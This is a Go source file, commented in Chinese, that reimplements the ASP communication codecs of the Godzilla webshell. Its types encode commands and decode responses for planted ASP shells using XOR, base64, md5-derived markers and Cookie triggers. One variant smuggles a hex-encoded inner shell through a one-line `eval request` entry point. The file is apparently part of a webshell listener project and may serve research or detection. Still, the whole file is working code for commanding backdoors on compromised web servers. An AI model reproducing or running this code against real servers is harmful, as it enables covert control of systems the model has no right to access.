package codec

import (
	"encoding/base64"
	"net/url"
	"strings"

	"xuantong/webshelllistener/engines/godzilla/assets"
)

// ASP 系与其它语言的差异：
//   - 标记只取 6 位：md5(pass+key)[0:6] 与 md5(pass+key)[20:26]
//     （ASP 页面会吐大量 HTML，短标记更容易在噪声里定位）
//   - XOR 是 key[i % len(key)]（1 基下标），16 字节 key 时与 PHP 的 (i+1)&0xF 等价
//   - RAW 变体不加密、不 base64、无标记，靠 Content-Type + Cookie 传递

// aspCommon ASP 系公共参数。
type aspCommon struct {
	pass string
	key  []byte
}

func newASP(pass, secretKey string) aspCommon {
	return aspCommon{pass: pass, key: []byte(key16(secretKey))}
}

// aspMarks 返回 6 位左右标记。
func aspMarks(pass, key string) (string, string) {
	m := md5Hex(pass + key)
	return m[0:6], m[20:26]
}

// xorASP out[i] = in[i] ^ key[(i+1) % len(key)]
func xorASP(data, key []byte) []byte {
	out := make([]byte, len(data))
	n := len(key)
	for i := range data {
		out[i] = data[i] ^ key[(i+1)%n]
	}
	return out
}

// ---------------------------------------------------------------- ASP_BASE64

// ASPBase64 对应 AspBase64.java：body = pass=urlencode(base64(plain))，无加密。
type ASPBase64 struct{ aspCommon }

func (c ASPBase64) Name() string        { return "ASP_BASE64" }
func (c ASPBase64) Wraps() bool         { return true }
func (c ASPBase64) ContentType() string { return "application/x-www-form-urlencoded" }

func (c ASPBase64) Encode(plain []byte) ([]byte, error) {
	return []byte(c.pass + "=" + url.QueryEscape(base64.StdEncoding.EncodeToString(plain))), nil
}

func (c ASPBase64) Decode(resp []byte) ([]byte, error) {
	l, r := aspMarks(c.pass, string(c.key))
	mid, err := middle(resp, l, r)
	if err != nil {
		return nil, err
	}
	return decodeBase64Tolerant(string(mid))
}

// ---------------------------------------------------------------- ASP_XOR_BASE64

// ASPXorBase64 对应 AspXorBae64.java：XOR 后再 base64。
type ASPXorBase64 struct{ aspCommon }

func (c ASPXorBase64) Name() string        { return "ASP_XOR_BASE64" }
func (c ASPXorBase64) Wraps() bool         { return true }
func (c ASPXorBase64) ContentType() string { return "application/x-www-form-urlencoded" }

func (c ASPXorBase64) Encode(plain []byte) ([]byte, error) {
	enc := base64.StdEncoding.EncodeToString(xorASP(plain, c.key))
	return []byte(c.pass + "=" + url.QueryEscape(enc)), nil
}

func (c ASPXorBase64) Decode(resp []byte) ([]byte, error) {
	l, r := aspMarks(c.pass, string(c.key))
	mid, err := middle(resp, l, r)
	if err != nil {
		return nil, err
	}
	raw, err := decodeBase64Tolerant(string(mid))
	if err != nil {
		return nil, err
	}
	return xorASP(raw, c.key), nil
}

// ---------------------------------------------------------------- ASP_RAW

// ASPRaw 对应 AspRaw.java：明文直传（连 base64 都没有）。
// 马端靠 Content-Type: application/octet-stream + Cookie: <pass>=user 认出来。
type ASPRaw struct{ aspCommon }

func (c ASPRaw) Name() string { return "ASP_RAW" }
func (c ASPRaw) Wraps() bool  { return false }

func (c ASPRaw) Headers() map[string]string {
	return map[string]string{
		"Content-Type": "application/octet-stream",
		"Cookie":       c.pass + "=user;",
	}
}

func (c ASPRaw) Encode(plain []byte) ([]byte, error) { return plain, nil }
func (c ASPRaw) Decode(resp []byte) ([]byte, error)  { return resp, nil }

// ---------------------------------------------------------------- ASP_XOR_RAW

// ASPXorRaw 对应 AspXorRaw.java：XOR 后明文直传。
type ASPXorRaw struct{ aspCommon }

func (c ASPXorRaw) Name() string { return "ASP_XOR_RAW" }
func (c ASPXorRaw) Wraps() bool  { return false }

func (c ASPXorRaw) Headers() map[string]string {
	return map[string]string{
		"Content-Type": "application/octet-stream",
		"Cookie":       c.pass + "=user;",
	}
}

func (c ASPXorRaw) Encode(plain []byte) ([]byte, error) { return xorASP(plain, c.key), nil }

func (c ASPXorRaw) Decode(resp []byte) ([]byte, error) {
	if len(resp) == 0 {
		return nil, ErrMarkerNotFound
	}
	return xorASP(resp, c.key), nil
}

// ---------------------------------------------------------------- ASP_EVAL_BASE64

// ASPEvalBase64 对应 AspEvalBase64.java：
// 入口马只有一行 `eval request("{pass}")`，真正的 shell 每次随请求带过去
// （hex 编码后塞进 evalRequest 模板，两层 URL 编码）。
//
//	body   = pass=<chopper>&<secretKey>=urlencode(base64(plain))
//	marker = md5(secretKey + md5(key16)[0:16]) 的 6 位
type ASPEvalBase64 struct {
	aspCommon
	secretKey string
	chopper   string
}

// NewASPEval 构造 ASP_EVAL_BASE64。
func NewASPEval(pass, secretKey string) ASPEvalBase64 {
	c := ASPEvalBase64{aspCommon: newASP(pass, secretKey), secretKey: secretKey}
	c.chopper = buildASPChopper(secretKey)
	return c
}

// buildASPChopper 生成携带内层 shell 的 eval 代码。
// 内层 shell：pass = secretKey，key = md5(key16)[0:16]（见 AspEvalBase64.init）。
func buildASPChopper(secretKey string) string {
	keyX := key16(secretKey)
	innerKey := md5Hex(keyX)[:16]
	left, right := aspMarks(secretKey, innerKey)

	shell := string(assets.ASPShellTemplate("AspBase64"))
	shell = strings.ReplaceAll(shell, "{pass}", secretKey)
	shell = strings.ReplaceAll(shell, "{secretKey}", innerKey)
	shell = strings.ReplaceAll(shell, "{findStrLeft}", left)
	shell = strings.ReplaceAll(shell, "{findStrRight}", right)
	shell = strings.ReplaceAll(shell, "<%", "")
	shell = strings.ReplaceAll(shell, "%>", "")

	hexCode := hexEncode([]byte(shell))
	req := string(assets.ASPEvalRequestTemplate())
	req = strings.ReplaceAll(req, "{hexCode}", hexCode)
	return url.QueryEscape(req)
}

func hexEncode(b []byte) string {
	const hexdigits = "0123456789abcdef"
	out := make([]byte, 0, len(b)*2)
	for _, c := range b {
		out = append(out, hexdigits[c>>4], hexdigits[c&0x0F])
	}
	return string(out)
}

func (c ASPEvalBase64) Name() string        { return "ASP_EVAL_BASE64" }
func (c ASPEvalBase64) Wraps() bool         { return true }
func (c ASPEvalBase64) ContentType() string { return "application/x-www-form-urlencoded" }

func (c ASPEvalBase64) Encode(plain []byte) ([]byte, error) {
	body := c.pass + "=" + c.chopper + "&" + c.secretKey + "=" +
		url.QueryEscape(base64.StdEncoding.EncodeToString(plain))
	return []byte(body), nil
}

func (c ASPEvalBase64) Decode(resp []byte) ([]byte, error) {
	innerKey := md5Hex(key16(c.secretKey))[:16]
	l, r := aspMarks(c.secretKey, innerKey)
	mid, err := middle(resp, l, r)
	if err != nil {
		return nil, err
	}
	return decodeBase64Tolerant(string(mid))
}
